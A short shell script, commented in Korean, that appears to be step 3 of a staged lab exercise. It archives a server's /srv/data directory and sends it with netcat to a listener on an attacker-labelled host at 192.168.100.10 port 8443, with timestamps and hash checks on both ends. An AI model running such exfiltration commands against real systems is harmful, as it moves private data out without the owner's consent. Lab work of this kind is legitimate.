#!/bin/sh
# 단계 3 — 데이터 반출 (INT → ATK TCP 8443). ATK 수신 대기를 먼저 켠다.
#
# [ATK] ① 수신 대기 (창 유지)
#   echo "S3 $(date -Is)"; nc -l 8443 > ~/received.tgz
#
# [INT] ② 압축 → 해시 → 전송
echo "S3 $(date -Is)"
tar czf /tmp/data.tgz -C /srv data
ls -l /tmp/data.tgz; sha256sum /tmp/data.tgz
nc -w 5 192.168.100.10 8443 < /tmp/data.tgz
echo "SENT $(date -Is)"
#
# [ATK] ③ 수신 파일 크기·해시가 INT와 같은지 확인
#   ls -l ~/received.tgz; sha256sum ~/received.tgz
